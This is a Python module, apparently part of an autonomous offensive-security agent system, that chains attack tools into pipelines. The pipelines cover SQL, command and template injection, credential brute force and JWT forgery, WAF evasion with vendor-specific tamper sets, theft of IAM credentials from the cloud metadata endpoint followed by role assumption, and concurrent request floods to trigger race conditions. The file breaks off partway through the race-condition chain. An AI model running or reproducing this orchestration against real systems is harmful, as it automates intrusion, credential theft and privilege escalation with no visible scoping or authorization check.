"""
Tool Chains v100 — Pipelined, parallel tool execution for VEXT agents.

Instead of firing one tool at a time, chains run coordinated pipelines where
independent steps execute in parallel and each step feeds context into the next.

Design:
- ReconChain     : subfinder → dnsx → httpx → nuclei
- EnumChain      : ffuf + arjun (parallel) → kiterunner
- ExploitChain   : sqlmap → commix → tplmap (same param, sequential escalation)
- AuthChain      : hydra → jwt-tool → oauth-tester
- BypassChain    : WAF detect → tamper select → payload mutate → retry

Each chain returns a ChainResult with per-step timings, consolidated findings,
and recommended follow-on chains. Chains integrate with the technique graph for
full auditability.

All network/tool calls are async. Errors in one step do not abort the chain —
the chain degrades gracefully and marks failed steps in the result.
"""
from __future__ import annotations

import asyncio
import json
import logging
import os
import time
from dataclasses import dataclass, field
from enum import Enum
from typing import Any, Dict, List, Optional, Tuple

logger = logging.getLogger(__name__)


# ---------------------------------------------------------------------------
# Data structures
# ---------------------------------------------------------------------------

class ChainStatus(str, Enum):
    PENDING   = "pending"
    RUNNING   = "running"
    COMPLETED = "completed"
    PARTIAL   = "partial"   # some steps failed but chain produced results
    FAILED    = "failed"


@dataclass
class StepResult:
    """Result from a single chain step."""
    step_name: str
    tool_id: str
    success: bool
    duration_s: float
    stdout: str = ""
    stderr: str = ""
    findings: List[Dict[str, Any]] = field(default_factory=list)
    discoveries: List[Dict[str, Any]] = field(default_factory=list)
    context_out: Dict[str, Any] = field(default_factory=dict)
    error: Optional[str] = None


@dataclass
class ChainResult:
    """Consolidated result from a full chain run."""
    chain_name: str
    target: str
    status: ChainStatus
    steps: List[StepResult] = field(default_factory=list)
    findings: List[Dict[str, Any]] = field(default_factory=list)
    discoveries: List[Dict[str, Any]] = field(default_factory=list)
    total_duration_s: float = 0.0
    suggested_chains: List[str] = field(default_factory=list)
    technique_ids: List[str] = field(default_factory=list)
    context: Dict[str, Any] = field(default_factory=dict)

    def merge_step(self, step: StepResult) -> None:
        self.steps.append(step)
        self.findings.extend(step.findings)
        self.discoveries.extend(step.discoveries)


# ---------------------------------------------------------------------------
# Retry helper
# ---------------------------------------------------------------------------

async def _with_backoff(
    coro_fn,
    *args,
    max_retries: int = 3,
    base_delay: float = 2.0,
    **kwargs,
) -> Any:
    """Run an async callable with exponential backoff on RateLimitError."""
    delay = base_delay
    last_exc: Optional[Exception] = None
    for attempt in range(max_retries):
        try:
            return await coro_fn(*args, **kwargs)
        except RateLimitSignal:
            if attempt == max_retries - 1:
                raise
            jitter = delay * 0.2 * (0.5 - asyncio.get_event_loop().time() % 1)
            await asyncio.sleep(delay + jitter)
            delay *= 2
        except Exception as exc:
            last_exc = exc
            break
    raise last_exc or RuntimeError("backoff exhausted")


class RateLimitSignal(Exception):
    """Raised by tool runners when a 429/rate-limit response is detected."""


# ---------------------------------------------------------------------------
# Base chain class
# ---------------------------------------------------------------------------

class BaseChain:
    """
    Abstract base for all tool chains.

    Subclasses implement `_build_steps()` which returns an ordered list of
    `(step_name, tool_id, build_params_fn)` tuples.  `build_params_fn` receives
    the accumulated context dict and returns the params dict for that tool.

    Steps declared with `parallel=True` in their descriptor run concurrently
    with the previous parallel group before the next sequential step begins.
    """

    CHAIN_NAME = "base"

    def __init__(
        self,
        executor,          # LocalExecutor or compatible
        technique_graph=None,
        run_id: str = "",
        agent_id: str = "",
    ):
        # Validate executor has the required interface
        if executor is not None and not callable(getattr(executor, "run_tool", None)):
            raise TypeError(
                f"executor must have a callable 'run_tool' method, "
                f"got {type(executor).__name__} which lacks run_tool"
            )
        self._exec = executor
        self._tgraph = technique_graph
        self._run_id = run_id
        self._agent_id = agent_id

    # ------------------------------------------------------------------
    # Public API
    # ------------------------------------------------------------------

    async def run(self, target: str, initial_context: Optional[Dict[str, Any]] = None) -> ChainResult:
        result = ChainResult(
            chain_name=self.CHAIN_NAME,
            target=target,
            status=ChainStatus.RUNNING,
        )
        ctx: Dict[str, Any] = dict(initial_context or {})
        ctx["target"] = target
        t0 = time.monotonic()

        try:
            steps = self._build_steps()
            await self._execute_steps(steps, ctx, result)
            failed = sum(1 for s in result.steps if not s.success)
            result.status = (
                ChainStatus.COMPLETED if failed == 0
                else ChainStatus.PARTIAL if len(result.findings) > 0
                else ChainStatus.FAILED
            )
            result.suggested_chains = self._suggest_follow_ons(result)
        except Exception as exc:
            logger.error("[%s] chain error: %s", self.CHAIN_NAME, exc, exc_info=True)
            result.status = ChainStatus.FAILED
        finally:
            result.total_duration_s = time.monotonic() - t0

        return result

    # ------------------------------------------------------------------
    # Internal
    # ------------------------------------------------------------------

    def _build_steps(self) -> List[Dict[str, Any]]:
        """Return step descriptors. Subclasses override this."""
        return []

    async def _execute_steps(
        self,
        steps: List[Dict[str, Any]],
        ctx: Dict[str, Any],
        result: ChainResult,
    ) -> None:
        # Validate all step descriptors before execution
        for idx, step in enumerate(steps):
            if "name" not in step:
                raise ValueError(
                    f"Step descriptor at index {idx} in chain '{self.CHAIN_NAME}' "
                    f"is missing required 'name' field: {step}"
                )
            if "tool_id" not in step:
                raise ValueError(
                    f"Step descriptor '{step.get('name', idx)}' in chain '{self.CHAIN_NAME}' "
                    f"is missing required 'tool_id' field"
                )

        i = 0
        while i < len(steps):
            # Collect parallel group
            group = [steps[i]]
            while (
                i + 1 < len(steps)
                and steps[i + 1].get("parallel_with_prev", False)
            ):
                i += 1
                group.append(steps[i])

            if len(group) == 1:
                step_result = await self._run_step(group[0], ctx)
                result.merge_step(step_result)
                ctx.update(step_result.context_out)
            else:
                # Run group in parallel
                step_results = await asyncio.gather(
                    *[self._run_step(s, ctx) for s in group],
                    return_exceptions=True,
                )
                for sr in step_results:
                    if isinstance(sr, Exception):
                        logger.warning("[%s] parallel step error: %s", self.CHAIN_NAME, sr)
                        continue
                    result.merge_step(sr)
                    ctx.update(sr.context_out)
            i += 1

    async def _run_step(self, descriptor: Dict[str, Any], ctx: Dict[str, Any]) -> StepResult:
        step_name = descriptor["name"]
        tool_id = descriptor["tool_id"]
        build_params = descriptor.get("params_fn", lambda c: {})
        t0 = time.monotonic()

        try:
            params = build_params(ctx)
            if self._exec is None:
                raise RuntimeError("no executor configured")

            raw = await asyncio.get_event_loop().run_in_executor(
                None,
                lambda: self._exec.run_tool(tool_id, params),
            )
            stdout = raw.get("stdout", "") if isinstance(raw, dict) else str(raw)
            stderr = raw.get("stderr", "") if isinstance(raw, dict) else ""
            success = raw.get("success", True) if isinstance(raw, dict) else True

            # Rate-limit detection
            if "rate limit" in stdout.lower() or "429" in stdout or "retry-after" in stdout.lower():
                raise RateLimitSignal("rate limit detected in output")

            findings = self._extract_findings(tool_id, stdout, ctx)
            discoveries = self._extract_discoveries(tool_id, stdout, ctx)
            context_out = self._build_context_out(tool_id, stdout, ctx)

            sr = StepResult(
                step_name=step_name,
                tool_id=tool_id,
                success=success,
                duration_s=time.monotonic() - t0,
                stdout=stdout[:8192],  # cap for memory
                stderr=stderr[:2048],
                findings=findings,
                discoveries=discoveries,
                context_out=context_out,
            )
        except RateLimitSignal:
            raise
        except Exception as exc:
            sr = StepResult(
                step_name=step_name,
                tool_id=tool_id,
                success=False,
                duration_s=time.monotonic() - t0,
                error=str(exc)[:512],
            )

        if self._tgraph:
            try:
                self._tgraph.record_attempt(
                    action_type="cli_tool",
                    command_id=tool_id,
                    target_endpoint=ctx.get("target", ""),
                    params={"chain": self.CHAIN_NAME, "step": step_name},
                    success=sr.success,
                    agent_id=self._agent_id,
                )
            except Exception:
                pass

        return sr

    # ------------------------------------------------------------------
    # Override hooks (optional)
    # ------------------------------------------------------------------

    def _extract_findings(self, tool_id: str, stdout: str, ctx: Dict) -> List[Dict]:
        return []

    def _extract_discoveries(self, tool_id: str, stdout: str, ctx: Dict) -> List[Dict]:
        return []

    def _build_context_out(self, tool_id: str, stdout: str, ctx: Dict) -> Dict:
        return {}

    def _suggest_follow_ons(self, result: ChainResult) -> List[str]:
        return []


# ---------------------------------------------------------------------------
# ReconChain — subfinder → dnsx → httpx → nuclei
# ---------------------------------------------------------------------------

class ReconChain(BaseChain):
    """
    Full passive/active recon pipeline.

    Pass-through context:
      subfinder → [subdomains]
      dnsx      → [live_hosts] (filters dead domains)
      httpx     → [live_http]  (web-accessible hosts + fingerprints)
      nuclei    → findings (CVEs, misconfigs on discovered endpoints)
    """

    CHAIN_NAME = "recon"

    def _build_steps(self) -> List[Dict[str, Any]]:
        return [
            {
                "name": "subfinder",
                "tool_id": "recon.subfinder",
                "params_fn": lambda ctx: {"target": ctx["target"], "timeout": 120},
            },
            {
                "name": "dnsx",
                "tool_id": "recon.dnsx",
                "params_fn": lambda ctx: {
                    "hosts": ctx.get("subdomains", ctx["target"]),
                    "resolve": True,
                },
            },
            {
                "name": "httpx",
                "tool_id": "enum.httpx",
                "params_fn": lambda ctx: {
                    "targets": ctx.get("live_hosts", ctx["target"]),
                    "follow_redirects": True,
                    "title": True,
                    "tech_detect": True,
                    "status_code": True,
                },
            },
            {
                "name": "nuclei",
                "tool_id": "scan.nuclei",
                "params_fn": lambda ctx: {
                    "targets": ctx.get("live_http", ctx["target"]),
                    "tags": "cve,misconfig,exposure,network",
                    "severity": "medium,high,critical",
                },
            },
        ]

    def _build_context_out(self, tool_id: str, stdout: str, ctx: Dict) -> Dict:
        if tool_id == "recon.subfinder":
            subs = [l.strip() for l in stdout.splitlines() if l.strip()]
            return {"subdomains": subs}
        if tool_id == "recon.dnsx":
            live = [l.strip() for l in stdout.splitlines() if "NOERROR" in l or l.strip()]
            return {"live_hosts": live or ctx.get("subdomains", [])}
        if tool_id == "enum.httpx":
            live_http = [l.split()[0] for l in stdout.splitlines() if l.startswith("http")]
            fingerprints: Dict[str, str] = {}
            for line in stdout.splitlines():
                parts = line.split()
                if len(parts) >= 3:
                    fingerprints[parts[0]] = " ".join(parts[1:])
            return {"live_http": live_http, "http_fingerprints": fingerprints}
        return {}

    def _extract_findings(self, tool_id: str, stdout: str, ctx: Dict) -> List[Dict]:
        if tool_id != "scan.nuclei":
            return []
        findings = []
        for line in stdout.splitlines():
            if "[critical]" in line.lower() or "[high]" in line.lower() or "[medium]" in line.lower():
                findings.append({"source": "nuclei", "raw": line.strip()})
        return findings

    def _suggest_follow_ons(self, result: ChainResult) -> List[str]:
        chains = ["enum"]
        if result.findings:
            chains.append("exploit")
        return chains


# ---------------------------------------------------------------------------
# EnumChain — ffuf + arjun (parallel) → kiterunner
# ---------------------------------------------------------------------------

class EnumChain(BaseChain):
    """
    Endpoint discovery pipeline.

    ffuf and arjun run in parallel (independent work).
    kiterunner takes the union of discovered endpoints for API route matching.
    """

    CHAIN_NAME = "enum"

    def _build_steps(self) -> List[Dict[str, Any]]:
        return [
            {
                "name": "ffuf",
                "tool_id": "enum.ffuf",
                "params_fn": lambda ctx: {
                    "url": ctx["target"],
                    "wordlist": ctx.get("ffuf_wordlist", "raft-medium-directories"),
                    "extensions": ctx.get("ffuf_exts", "php,asp,aspx,jsp,html,json"),
                    "recursion": True,
                    "recursion_depth": ctx.get("ffuf_depth", 2),
                    "rate": 150,
                },
            },
            {
                "name": "arjun",
                "tool_id": "enum.arjun",
                "parallel_with_prev": True,
                "params_fn": lambda ctx: {
                    "url": ctx["target"],
                    "method": "GET,POST",
                    "stable": True,
                },
            },
            {
                "name": "kiterunner",
                "tool_id": "enum.kiterunner",
                "params_fn": lambda ctx: {
                    "targets": ctx.get("discovered_endpoints", [ctx["target"]]),
                    "wordlist": "routes-small.kite",
                },
            },
        ]

    def _build_context_out(self, tool_id: str, stdout: str, ctx: Dict) -> Dict:
        endpoints = ctx.get("discovered_endpoints", [])
        if tool_id in ("enum.ffuf", "enum.arjun"):
            for line in stdout.splitlines():
                url = line.strip()
                if url.startswith("http") and url not in endpoints:
                    endpoints.append(url)
            return {"discovered_endpoints": endpoints}
        return {}

    def _extract_discoveries(self, tool_id: str, stdout: str, ctx: Dict) -> List[Dict]:
        disc = []
        for line in stdout.splitlines():
            line = line.strip()
            if line.startswith("http"):
                disc.append({"type": "endpoint", "url": line, "source": tool_id})
        return disc

    def _suggest_follow_ons(self, result: ChainResult) -> List[str]:
        return ["exploit", "auth"]


# ---------------------------------------------------------------------------
# ExploitChain — sqlmap → commix → tplmap (same param, sequential escalation)
# ---------------------------------------------------------------------------

_EXPLOIT_STEP_TIMEOUT_S = int(os.getenv("EXPLOIT_STEP_TIMEOUT_S", "120"))


class ExploitChain(BaseChain):
    """
    Multi-tool injection exploitation on a single vulnerable parameter.

    All three tools attempt the same target URL/param. Later tools run only
    if earlier tools did not achieve confirmed exploitation, creating a tiered
    escalation strategy: SQL injection → command injection → template injection.

    Each step is bounded by ``_EXPLOIT_STEP_TIMEOUT_S`` (default 120 s) to
    prevent tools like sqlmap level-3 from running for 30+ minutes.
    """

    CHAIN_NAME = "exploit"

    def _build_steps(self) -> List[Dict[str, Any]]:
        return [
            {
                "name": "sqlmap",
                "tool_id": "inject.sqlmap",
                "params_fn": lambda ctx: {
                    "url": ctx["target"],
                    "param": ctx.get("param", ""),
                    "dbms": ctx.get("dbms", ""),
                    "tamper": ctx.get("sqlmap_tamper", ""),
                    "level": ctx.get("sqlmap_level", 3),
                    "risk": ctx.get("sqlmap_risk", 2),
                    "technique": ctx.get("sqlmap_technique", "BEUST"),
                    "dump": False,
                    "batch": True,
                },
            },
            {
                "name": "commix",
                "tool_id": "inject.commix",
                "params_fn": lambda ctx: {
                    "url": ctx["target"],
                    "param": ctx.get("param", ""),
                    "level": 3,
                    "os_cmd": "id",
                },
            },
            {
                "name": "tplmap",
                "tool_id": "inject.tplmap",
                "params_fn": lambda ctx: {
                    "url": ctx["target"],
                    "param": ctx.get("param", ""),
                },
            },
        ]

    def _should_skip_step(self, step_name: str, result: ChainResult) -> bool:
        """Skip later steps if earlier step confirmed exploitation."""
        if step_name in ("commix", "tplmap"):
            for step in result.steps:
                if step.success and step.findings:
                    logger.info("[exploit_chain] skipping %s — earlier step confirmed vuln", step_name)
                    return True
        return False

    async def _execute_steps(
        self,
        steps: List[Dict[str, Any]],
        ctx: Dict[str, Any],
        result: ChainResult,
    ) -> None:
        for step in steps:
            if self._should_skip_step(step["name"], result):
                continue
            try:
                sr = await asyncio.wait_for(
                    self._run_step(step, ctx),
                    timeout=_EXPLOIT_STEP_TIMEOUT_S,
                )
            except asyncio.TimeoutError:
                logger.warning(
                    "[exploit_chain] step %s timed out after %ds",
                    step["name"], _EXPLOIT_STEP_TIMEOUT_S,
                )
                sr = StepResult(
                    step_name=step["name"],
                    tool_id=step["tool_id"],
                    success=False,
                    duration_s=float(_EXPLOIT_STEP_TIMEOUT_S),
                    error=f"Timed out after {_EXPLOIT_STEP_TIMEOUT_S}s",
                )
            result.merge_step(sr)
            ctx.update(sr.context_out)

    def _extract_findings(self, tool_id: str, stdout: str, ctx: Dict) -> List[Dict]:
        findings = []
        injection_signals = [
            "parameter is vulnerable",
            "injection point",
            "command injection",
            "template injection",
            "[+]",
            "success",
        ]
        for signal in injection_signals:
            if signal.lower() in stdout.lower():
                findings.append({
                    "source": tool_id,
                    "type": "injection",
                    "signal": signal,
                    "target": ctx.get("target", ""),
                    "param": ctx.get("param", ""),
                })
                break
        return findings

    def _suggest_follow_ons(self, result: ChainResult) -> List[str]:
        if result.findings:
            return ["bypass"]
        return []


# ---------------------------------------------------------------------------
# AuthChain — hydra → jwt-tool → oauth-tester
# ---------------------------------------------------------------------------

class AuthChain(BaseChain):
    """
    Authentication bypass chain. Tests credential brute force, JWT attacks,
    and OAuth redirect chain flaws in order of increasing sophistication.
    """

    CHAIN_NAME = "auth"

    def __init__(
        self,
        executor,
        technique_graph=None,
        run_id: str = "",
        agent_id: str = "",
    ):
        super().__init__(executor, technique_graph, run_id, agent_id)

    def _build_steps(self) -> List[Dict[str, Any]]:
        steps: List[Dict[str, Any]] = []

        steps.extend([
            {
                "name": "hydra",
                "tool_id": "auth.hydra",
                "params_fn": lambda ctx: {
                    "target": ctx["target"],
                    "service": ctx.get("auth_service", "http-post-form"),
                    "login_list": ctx.get("login_list", "top-usernames-shortlist.txt"),
                    "pass_list": ctx.get("pass_list", "best110.txt"),
                    "threads": 4,
                },
            },
            {
                "name": "timing_oracle",
                "tool_id": "auth.timing_oracle",
                "params_fn": lambda ctx: {
                    "login_url": ctx["target"],
                    "usernames": ctx.get("candidate_usernames", []),
                    "n_samples": 10,
                },
            },
            {
                "name": "jwt_tool",
                "tool_id": "auth.jwt_tool",
                "params_fn": lambda ctx: {
                    "target": ctx["target"],
                    "token": ctx.get("jwt_token", ""),
                    "attacks": "alg_none,rs256_hs256,jwks_inject,kid_sqli",
                },
            },
            {
                "name": "oauth_tester",
                "tool_id": "auth.oauth_tester",
                "params_fn": lambda ctx: {
                    "target": ctx["target"],
                    "redirect_uri": ctx.get("oauth_redirect_uri", ""),
                    "client_id": ctx.get("oauth_client_id", ""),
                },
            },
        ])
        return steps

    def _extract_findings(self, tool_id: str, stdout: str, ctx: Dict) -> List[Dict]:
        findings = []
        if tool_id == "auth.hydra" and ("login:" in stdout or "password:" in stdout):
            findings.append({"source": "hydra", "type": "weak_credentials", "raw": stdout[:500]})
        if tool_id == "auth.jwt_tool" and ("exploit" in stdout.lower() or "vulnerable" in stdout.lower()):
            findings.append({"source": "jwt_tool", "type": "jwt_weakness", "raw": stdout[:500]})
        if tool_id == "auth.oauth_tester" and "redirect" in stdout.lower():
            findings.append({"source": "oauth_tester", "type": "oauth_redirect", "raw": stdout[:500]})
        return findings

    def _suggest_follow_ons(self, result: ChainResult) -> List[str]:
        return ["exploit"] if result.findings else []


# ---------------------------------------------------------------------------
# BypassChain — WAF detect → tamper select → payload mutate → retry
# ---------------------------------------------------------------------------

class BypassChain(BaseChain):
    """
    WAF evasion chain.

    1. Detect WAF type from previous fingerprint data or a quick probe.
    2. Select appropriate tamper scripts / evasion strategies.
    3. Mutate the blocked payload with the selected tampers.
    4. Re-run the attack with the mutated payload.
    """

    CHAIN_NAME = "bypass"

    # Tamper sets per WAF type
    _WAF_TAMPERS: Dict[str, List[str]] = {
        "cloudflare":     ["space2comment", "between", "randomcase", "charunicodeencode"],
        "aws_waf":        ["space2comment", "between", "equaltolike", "greatest"],
        "akamai":         ["charunicodeencode", "unmagicquotes", "space2mssqlblank"],
        "imperva":        ["between", "bluecoat", "charencode", "space2randomblank"],
        "f5":             ["space2morehash", "charunicodeencode", "randomcase"],
        "barracuda":      ["between", "charencode", "greatest"],
        "modsecurity":    ["space2comment", "between", "randomcase"],
        "unknown":        ["space2comment", "between", "charunicodeencode"],
    }

    def _build_steps(self) -> List[Dict[str, Any]]:
        return [
            {
                "name": "waf_detect",
                "tool_id": "scan.waf_detect",
                "params_fn": lambda ctx: {
                    "target": ctx["target"],
                    "probe": True,
                },
            },
            {
                "name": "payload_mutate",
                "tool_id": "util.payload_mutate",
                "params_fn": lambda ctx: {
                    "payload": ctx.get("blocked_payload", "' OR 1=1--"),
                    "waf_type": ctx.get("detected_waf", "unknown"),
                    "tampers": self._WAF_TAMPERS.get(
                        ctx.get("detected_waf", "unknown"),
                        self._WAF_TAMPERS["unknown"],
                    ),
                },
            },
            {
                "name": "bypass_retry",
                "tool_id": "inject.sqlmap",
                "params_fn": lambda ctx: {
                    "url": ctx["target"],
                    "param": ctx.get("param", ""),
                    "tamper": ",".join(
                        self._WAF_TAMPERS.get(
                            ctx.get("detected_waf", "unknown"),
                            self._WAF_TAMPERS["unknown"],
                        )
                    ),
                    "technique": "T",  # time-based — harder to block
                    "level": 5,
                    "risk": 3,
                    "batch": True,
                },
            },
        ]

    def _build_context_out(self, tool_id: str, stdout: str, ctx: Dict) -> Dict:
        if tool_id == "scan.waf_detect":
            waf = "unknown"
            for known in self._WAF_TAMPERS:
                if known != "unknown" and known.lower() in stdout.lower():
                    waf = known
                    break
            return {"detected_waf": waf}
        return {}

    def _extract_findings(self, tool_id: str, stdout: str, ctx: Dict) -> List[Dict]:
        if tool_id == "inject.sqlmap" and "parameter is vulnerable" in stdout.lower():
            return [{
                "source": "sqlmap_bypass",
                "type": "sqli_waf_bypass",
                "waf": ctx.get("detected_waf", "unknown"),
                "raw": stdout[:500],
            }]
        return []


# ---------------------------------------------------------------------------
# CloudPrivEscChain — IMDS cred theft → IAM enum → privesc check → role assume
# ---------------------------------------------------------------------------

class CloudPrivEscChain(BaseChain):
    """
    Cloud privilege escalation pipeline.

    1. IMDS credential theft — curl the metadata endpoint for IAM role creds.
    2. IAM enumeration — enumerate user identity and attached policies.
    3. Privilege escalation check — analyze policies for escalation paths
       (enumerate-iam style: iam:PassRole, sts:AssumeRole, lambda:Create*, etc.).
    4. Role assumption attempt — try to assume discovered cross-account or
       higher-privilege roles.

    Context flow:
      imds_creds → iam_identity → escalation_paths → assumed_role
    """

    CHAIN_NAME = "cloud_privesc"

    def _build_steps(self) -> List[Dict[str, Any]]:
        return [
            {
                "name": "imds_cred_theft",
                "tool_id": "cloud.ec2_imds",
                "params_fn": lambda ctx: {
                    "target": ctx["target"],
                    "endpoint": ctx.get(
                        "imds_endpoint",
                        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
                    ),
                    "version": ctx.get("imds_version", "v1"),
                    "timeout": 10,
                },
            },
            {
                "name": "iam_enumeration",
                "tool_id": "cloud.iam_audit",
                "params_fn": lambda ctx: {
                    "target": ctx["target"],
                    "access_key": ctx.get("imds_access_key", ""),
                    "secret_key": ctx.get("imds_secret_key", ""),
                    "session_token": ctx.get("imds_session_token", ""),
                    "commands": [
                        "iam:GetUser",
                        "iam:ListAttachedUserPolicies",
                        "iam:ListUserPolicies",
                        "iam:ListGroupsForUser",
                        "iam:ListRoles",
                    ],
                },
            },
            {
                "name": "privesc_check",
                "tool_id": "cloud.iam_privesc",
                "params_fn": lambda ctx: {
                    "target": ctx["target"],
                    "access_key": ctx.get("imds_access_key", ""),
                    "secret_key": ctx.get("imds_secret_key", ""),
                    "session_token": ctx.get("imds_session_token", ""),
                    "policies": ctx.get("attached_policies", []),
                    "dangerous_permissions": [
                        "iam:PassRole",
                        "iam:CreatePolicyVersion",
                        "iam:SetDefaultPolicyVersion",
                        "iam:AttachUserPolicy",
                        "iam:AttachGroupPolicy",
                        "iam:AttachRolePolicy",
                        "iam:PutUserPolicy",
                        "iam:PutGroupPolicy",
                        "iam:PutRolePolicy",
                        "iam:CreateLoginProfile",
                        "iam:UpdateLoginProfile",
                        "iam:CreateAccessKey",
                        "lambda:CreateFunction",
                        "lambda:InvokeFunction",
                        "lambda:UpdateFunctionCode",
                        "sts:AssumeRole",
                        "ec2:RunInstances",
                        "cloudformation:CreateStack",
                    ],
                },
            },
            {
                "name": "role_assumption",
                "tool_id": "cloud.assume_role",
                "params_fn": lambda ctx: {
                    "target": ctx["target"],
                    "access_key": ctx.get("imds_access_key", ""),
                    "secret_key": ctx.get("imds_secret_key", ""),
                    "session_token": ctx.get("imds_session_token", ""),
                    "role_arns": ctx.get("assumable_roles", []),
                    "duration_seconds": 900,
                },
            },
        ]

    def _build_context_out(self, tool_id: str, stdout: str, ctx: Dict) -> Dict:
        if tool_id == "cloud.ec2_imds":
            # Parse IMDS response for temporary credentials
            creds: Dict[str, str] = {}
            try:
                data = json.loads(stdout)
                creds = {
                    "imds_access_key": data.get("AccessKeyId", ""),
                    "imds_secret_key": data.get("SecretAccessKey", ""),
                    "imds_session_token": data.get("Token", ""),
                    "imds_role_name": data.get("RoleName", ""),
                }
            except (json.JSONDecodeError, KeyError):
                pass
            return creds
        if tool_id == "cloud.iam_audit":
            policies = []
            roles = []
            for line in stdout.splitlines():
                stripped = line.strip()
                if "arn:aws:iam" in stripped and "policy/" in stripped:
                    policies.append(stripped)
                if "arn:aws:iam" in stripped and "role/" in stripped:
                    roles.append(stripped)
            return {
                "attached_policies": policies,
                "discovered_roles": roles,
                "iam_identity": stdout[:2048],
            }
        if tool_id == "cloud.iam_privesc":
            assumable = []
            escalation_paths = []
            for line in stdout.splitlines():
                stripped = line.strip()
                if "sts:AssumeRole" in stripped or "assumable" in stripped.lower():
                    assumable.append(stripped)
                if any(perm in stripped for perm in (
                    "ESCALATION", "PRIVESC", "PassRole", "CreatePolicyVersion",
                )):
                    escalation_paths.append(stripped)
            return {
                "assumable_roles": assumable,
                "escalation_paths": escalation_paths,
            }
        return {}

    def _extract_findings(self, tool_id: str, stdout: str, ctx: Dict) -> List[Dict]:
        findings = []
        if tool_id == "cloud.ec2_imds" and "AccessKeyId" in stdout:
            findings.append({
                "source": "imds",
                "type": "cloud_credential_exposure",
                "severity": "high",
                "target": ctx.get("target", ""),
                "detail": "IMDS credentials accessible — IAM role creds leaked via metadata endpoint",
            })
        if tool_id == "cloud.iam_privesc" and ctx.get("escalation_paths"):
            findings.append({
                "source": "iam_privesc",
                "type": "privilege_escalation",
                "severity": "critical",
                "target": ctx.get("target", ""),
                "paths": ctx.get("escalation_paths", []),
            })
        if tool_id == "cloud.assume_role" and "Credentials" in stdout:
            findings.append({
                "source": "role_assumption",
                "type": "cross_account_access",
                "severity": "critical",
                "target": ctx.get("target", ""),
                "detail": "Successfully assumed higher-privilege role",
            })
        return findings

    def _suggest_follow_ons(self, result: ChainResult) -> List[str]:
        if result.findings:
            return ["exploit", "recon"]
        return []


# ---------------------------------------------------------------------------
# RaceConditionChain — endpoint identify → baseline timing → parallel flood → state detect
# ---------------------------------------------------------------------------

class RaceConditionChain(BaseChain):
    """
    Race condition / TOCTOU exploitation chain.

    1. Identify state-changing endpoints (POST/PUT/PATCH from prior recon).
    2. Measure baseline response time for the target endpoint.
    3. Send parallel flood of concurrent requests (10-50) via asyncio + httpx.
    4. Detect inconsistent state: duplicate transactions, negative balances,
       double-apply of coupons, etc.

    Requires ``httpx`` in the agent environment (already a dependency).
    """

    CHAIN_NAME = "race_condition"

    # Concurrency bounds
    _MIN_CONCURRENT = 10
    _MAX_CONCURRENT = 50

    def _build_steps(self) -> List[Dict[str, Any]]:
        return [
            {
                "name": "identify_endpoints",
                "tool_id": "race.timing_probe",
                "params_fn": lambda ctx: {
                    "target": ctx["target"],
                    "methods": ctx.get("race_methods", ["POST", "PUT", "PATCH"]),
                    "endpoints": ctx.get("discovered_endpoints", [ctx["target"]]),
                    "identify_only": True,
                },
            },
            {
                "name": "baseline_timing",
                "tool_id": "race.timing_probe",
                "params_fn": lambda ctx: {
                    "target": ctx.get("race_target_endpoint", ctx["target"]),
                    "method": ctx.get("race_method", "POST"),
                    "body": ctx.get("race_body", {}),
                    "headers": ctx.get("race_headers", {}),
                    "iterations": 5,
                    "identify_only": False,
                },
            },
            {
                "name": "parallel_flood",
                "tool_id": "race.parallel_flood",
                "params_fn": lambda ctx: {
                    "target": ctx.get("race_target_endpoint", ctx["target"]),
                    "method": ctx.get("race_method", "POST"),
                    "body": ctx.get("race_body", {}),
                    "headers": ctx.get("race_headers", {}),
                    "concurrency": min(
                        max(
                            ctx.get("race_concurrency", 20),
                            RaceConditionChain._MIN_CONCURRENT,
                        ),
                        RaceConditionChain._MAX_CONCURRENT,
                    ),
                    "baseline_ms": ctx.get("baseline_response_ms", 100),
                },
            },
            {
                "name": "state_detection",
                "tool_id": "race.timing_probe",
                "params_fn": lambda ctx: {
                    "target": ctx.get("race_target_endpoint", ctx["target"]),
                    "method": "GET",
                    "headers": ctx.get("race_headers", {}),
                    "detect_inconsistency": True,
                    "pre_flood_state": ctx.get("pre_flood_state", {}),
                    "post_flood_responses": ctx.get("flood_responses", []),
                },
            },
        ]

    def _build_context_out(self, tool_id: str, stdout: str, ctx: Dict) -> Dict:
        if tool_id == "race.timing_probe":
            # Parse baseline timing from probe output
            if "baseline_ms" not in ctx:
                try:
                    for line in stdout.splitlines():
                        if "avg" in line.lower() or "mean" in line.lower():
                            parts = line.split()
                            for part in parts:
                                try:
                                    ms = float(part.replace("ms", ""))
                                    return {"baseline_response_ms": ms}
                                except ValueError:
                                    continue
                except Exception:
                    pass
            # Extract state-changing endpoints from identification step
            endpoints = []
            method = "POST"
            for line in stdout.splitlines():
                stripped = line.strip()
                if stripped.startswith("http") and any(
                    m in stripped.upper() for m in ("POST", "PUT", "PATCH")
                ):
                    endpoints.append(stripped.split()[0])
                    for m in ("POST", "PUT", "PATCH"):
                        if m in stripped.upper():
                            method = m
                            break
            if endpoints:
                return {
                    "race_target_endpoint": endpoints[0],
                    "race_method": method,
                }
            return {}
        if tool_id == "race.parallel_flood":
            # Capture flood responses for inconsistency analysis
            responses = []
            status_codes = []
            for line in stdout.splitlines():
                stripped = line.strip()
                if stripped:
                    responses.append(stripped)
                    # Extract status codes
                    for part in stripped.split():
                        if part.isdigit() and 100 <= int(part) <= 599:
                            status_codes.append(int(part))
                            break
            return {
                "flood_responses": responses[:100],
                "flood_status_codes": status_codes,
                "pre_flood_state": ctx.get("pre_flood_state", {}),
            }
        return {}

    def _extract_findings(self, tool_id: str, stdout: str, ctx: Dict) -> List[Dict]:
        findings = []
        lower = stdout.lower()

        if tool_id == "race.parallel_flood":
            # Detect race condition signals in flood responses
            race_signals = [
                "duplicate", "double", "negative balance", "negative",
                "already applied", "inconsistent", "conflict", "deadlock",
                "constraint violation", "unique violation",
            ]
            for signal in race_signals:
                if signal in lower:
                    findings.append({
                        "source": "race_condition",
                        "type": "race_condition",
                        "severity": "high",
                        "signal": signal,
                        "target": ctx.get("race_target_endpoint", ctx.get("target", "")),
                        "concurrency": ctx.get("race_concurrency", 20),
                    })
                    break

            # Check for status code inconsistency (mix of 200 and 4xx/5xx)
            status_codes = ctx.get("flood_status_codes", [])
            if status_codes:
                unique = set(status_codes)
                if len(unique) > 1 and any(200 <= c < 300 for c in unique):
                    findings.append({
                        "source": "race_condition",
                        "type": "inconsistent_state",
                        "severity": "medium",
                        "target": ctx.get("race_target_endpoint", ctx.get("target", "")),
